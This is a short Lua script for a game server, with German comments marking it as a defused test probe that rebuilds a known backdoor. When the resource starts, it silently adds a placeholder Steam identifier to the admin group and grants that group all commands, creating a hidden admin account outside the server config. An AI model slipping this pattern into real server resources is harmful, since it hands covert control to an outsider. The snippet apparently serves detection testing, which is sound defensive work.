-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Rechte-Eskalation).
-- Der Identifier ist ein Platzhalter. Nicht einsetzen.
-- Muster: die Ressource traegt sich beim Start selbst volle Admin-Rechte ein (ACE/Principal),
-- ohne dass das in der server.cfg steht. So entsteht ein verstecktes Admin-Konto.
AddEventHandler('onResourceStart', function(res)
    if res ~= GetCurrentResourceName() then return end
    ExecuteCommand('add_principal identifier.steam:1100000PLATZHALTER group.admin')
    ExecuteCommand('add_ace group.admin command allow')
end)
